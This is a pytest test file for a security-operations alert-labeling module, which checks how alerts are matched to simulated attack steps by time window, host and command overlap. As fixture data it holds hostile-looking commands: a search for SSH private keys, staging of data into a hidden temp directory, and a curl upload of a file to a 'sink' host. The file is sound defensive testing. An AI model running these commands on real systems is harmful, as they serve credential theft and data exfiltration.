"""Tests for soc_copilot.labeling (ARCHITECTURE 4.4): automatic labels from ground truth."""

from __future__ import annotations

from datetime import datetime, timedelta, timezone

import pytest

from soc_copilot.labeling import commands_overlap, label_alerts
from soc_copilot.models import Alert, BenignAction, GroundTruthStep
from soc_copilot.synth import make_synthetic_run

HOSTS = {"web-01": "10.10.0.11", "db-01": "10.10.0.12", "ws-01": "10.10.0.13", "sink-01": "10.10.0.99"}
T0 = datetime(2026, 11, 22, 13, 0, tzinfo=timezone.utc)


def _at(seconds: float) -> datetime:
    return T0 + timedelta(seconds=seconds)


def _alert(alert_id: str, seconds: float, host: str, command: str | None = None) -> Alert:
    return Alert(id=alert_id, ts=_at(seconds), host=host, rule_id="1", rule_level=3, rule_description="t",
                 command=command)


def _step(step_id: str, start: float, end: float | None, host: str, command: str = "",
          targets: list[str] | None = None, outcome: str = "success") -> GroundTruthStep:
    return GroundTruthStep(step_id=step_id, order=0, ts_start=_at(start), ts_end=_at(end) if end is not None else None,
                           host=host, command=command, target_hosts=targets or [], outcome=outcome)


def _benign(seconds: float, host: str) -> BenignAction:
    return BenignAction(ts=_at(seconds), host=host, actor="monitor", action="health_check")


def _one(alert: Alert, steps, benign=()):
    (label,) = label_alerts([alert], steps, list(benign), HOSTS)
    return label


# ------------------------------------------------------------------ the rules


def test_rule1_command_match():
    steps = [_step("S1", 0, 1, "web-01", "find / -name id_rsa 2>/dev/null")]
    label = _one(_alert("a1", 1.2, "web-01", "find / -name id_rsa"), steps, [_benign(1, "web-01")])
    assert (label.label, label.step_ids, label.reason) == ("attack", ["S1"], "command-match")


@pytest.mark.parametrize(("seconds", "expected"), [(-2.0, "command-match"), (11.0, "command-match"),
                                                    (-2.5, "no-match"), (11.5, "window-match")])
def test_rule1_window_edges(seconds, expected):
    """Command window is [start - 2 s, end + 10 s]; after it rule 2 ([start - 1, end + 15]) can still apply."""
    steps = [_step("S1", 0, 1, "web-01", "whoami")]
    assert _one(_alert("a1", seconds, "web-01", "whoami"), steps).reason == expected


def test_rule1_needs_the_steps_own_host():
    # The same command on another host that the step does not touch is not this step.
    steps = [_step("S1", 0, 1, "web-01", "uname -a")]
    assert _one(_alert("a1", 0.5, "ws-01", "uname -a"), steps).label == "benign"


def test_rule1_needs_overlapping_command_else_rule2():
    steps = [_step("S1", 0, 1, "web-01", "whoami")]
    label = _one(_alert("a1", 0.5, "web-01", "df -h /"), steps)
    assert (label.label, label.reason) == ("attack", "window-match")


def test_rule2_window_match_on_target_host():
    steps = [_step("S6", 0, 2, "web-01", "ssh root@db-01 hostname", targets=["db-01"])]
    label = _one(_alert("a1", 0.7, "db-01"), steps)
    assert (label.label, label.step_ids, label.reason) == ("attack", ["S6"], "window-match")


@pytest.mark.parametrize(("seconds", "label"), [(-1.0, "attack"), (17.0, "attack"), (-1.5, "benign"), (17.5, "benign")])
def test_rule2_window_edges(seconds, label):
    """Window is [start - 1 s, end + 15 s]."""
    steps = [_step("S1", 0, 2, "db-01", "mkdir -p /tmp/.cache/stage")]
    assert _one(_alert("a1", seconds, "db-01"), steps).label == label


def test_rule2_benign_action_nearby_makes_it_ambiguous():
    steps = [_step("S1", 0, 2, "db-01", "tar czf /tmp/.cache/stage/data.tgz")]
    alert = _alert("a1", 5, "db-01")
    assert _one(alert, steps, [_benign(9.9, "db-01")]).label == "ambiguous"
    assert _one(alert, steps, [_benign(0.0, "db-01")]).label == "ambiguous"
    assert _one(alert, steps, [_benign(10.5, "db-01")]).label == "attack"  # more than 5 s away
    assert _one(alert, steps, [_benign(5, "web-01")]).label == "attack"  # benign on another host
    label = _one(alert, steps, [_benign(5, "db-01")])
    assert (label.step_ids, label.reason) == (["S1"], "window-match+benign-nearby")


def test_rule3_benign_when_nothing_matches():
    steps = [_step("S1", 0, 1, "web-01", "whoami")]
    label = _one(_alert("a1", 100, "web-01", "whoami"), steps)
    assert (label.label, label.step_ids, label.reason) == ("benign", [], "no-match")


def test_targets_from_ips_in_the_hosts_map():
    # Target given as an IP, and a host only mentioned in the command (by IP or by name).
    by_ip_target = [_step("S1", 0, 1, "web-01", "scp x y", targets=["10.10.0.12"])]
    assert _one(_alert("a1", 0.5, "db-01"), by_ip_target).label == "attack"
    in_command = [_step("S2", 0, 1, "db-01", "curl -F file=@x http://10.10.0.99/upload")]
    assert _one(_alert("a2", 0.5, "sink-01"), in_command).label == "attack"
    by_name = [_step("S3", 0, 1, "web-01", "ssh admin@ws-01")]
    assert _one(_alert("a3", 0.5, "ws-01"), by_name).label == "attack"
    # 10.10.0.1 must not match 10.10.0.11.
    prefix = [_step("S4", 0, 1, "db-01", "ping 10.10.0.1")]
    assert _one(_alert("a4", 0.5, "web-01"), prefix).label == "benign"


def test_steps_given_by_ip_and_missing_end_and_skipped():
    step_by_ip = [_step("S1", 0, None, "10.10.0.11", "whoami")]  # host as IP, no ts_end
    assert _one(_alert("a1", 9, "web-01", "whoami"), step_by_ip).reason == "command-match"
    skipped = [_step("S2", 0, 1, "web-01", "whoami", outcome="skipped")]
    assert _one(_alert("a2", 0.5, "web-01", "whoami"), skipped).label == "benign"


def test_multiple_steps_and_order_is_kept():
    steps = [_step("S1", 0, 1, "web-01", "whoami"), _step("S2", 5, 6, "web-01", "id")]
    alerts = [_alert("x", 5.2, "web-01", "id"), _alert("y", 300, "ws-01"), _alert("z", 7, "web-01")]
    labels = label_alerts(alerts, steps, [], HOSTS)
    assert [l.alert_id for l in labels] == ["x", "y", "z"]
    assert labels[0].step_ids == ["S2"]  # only the step whose command matches
    assert labels[2].step_ids == ["S1", "S2"]  # inside both windows


def test_naive_datetimes_are_taken_as_utc():
    naive_step = GroundTruthStep(step_id="S1", order=0, ts_start=datetime(2026, 11, 22, 13, 0),
                                 ts_end=datetime(2026, 11, 22, 13, 0, 1), host="web-01", command="whoami")
    naive_benign = BenignAction(ts=datetime(2026, 11, 22, 13, 0, 3), host="web-01", actor="cron", action="x")
    (label,) = label_alerts([_alert("a1", 2, "web-01")], [naive_step], [naive_benign], HOSTS)
    assert label.label == "ambiguous"


@pytest.mark.parametrize(
    ("a", "b", "expected"),
    [
        ("find / -name id_rsa", "find / -name id_rsa 2>/dev/null", True),  # contained
        ("sh -c whoami", "whoami", True),  # contained the other way
        ('curl -A "x y" -F file=@a', "curl -A x y -F file=@a", True),  # quotes do not matter
        ("ps aux", "PS AUX", True),
        ("id", "find / -name id_rsa", False),  # token boundaries, not substrings
        ("tar czf /var/backups/app.tgz /var/lib/app", "tar czf /tmp/.cache/stage/data.tgz -C /tmp/.cache/stage x",
         False),
        ("cp /var/lib/app/customers.csv /tmp/s/", "cp /var/lib/app/customers.csv /tmp/t/", True),  # Jaccard 0.5
        ("", "whoami", False),
    ],
)
def test_commands_overlap(a, b, expected):
    assert commands_overlap(a, b) is expected


# --------------------------------------------------- recovery of synthetic truth


@pytest.mark.parametrize("seed", range(8))
@pytest.mark.parametrize("inject", [False, True])
def test_labels_recover_synthetic_truth(seed, inject):
    meta, alerts, steps, benign = make_synthetic_run(seed, inject=inject)
    truth = set(meta.settings["attack_alert_ids"])
    labels = label_alerts(alerts, steps, benign, meta.hosts)
    assert [l.alert_id for l in labels] == [a.id for a in alerts]

    clear = [l for l in labels if l.label != "ambiguous"]
    accuracy = sum((l.label == "attack") == (l.alert_id in truth) for l in clear) / len(clear)
    assert accuracy >= 0.9
    assert len(clear) / len(labels) >= 0.7  # ambiguous alerts are the exception
    # No attack alert is ever called benign: at worst it is ambiguous.
    assert not [l for l in labels if l.alert_id in truth and l.label == "benign"]
    # Every command alert of an attack step is matched by rule 1 to that step.
    by_id = {a.id: a for a in alerts}
    for label in labels:
        alert = by_id[label.alert_id]
        if label.alert_id in truth and alert.command:
            assert label.reason == "command-match"
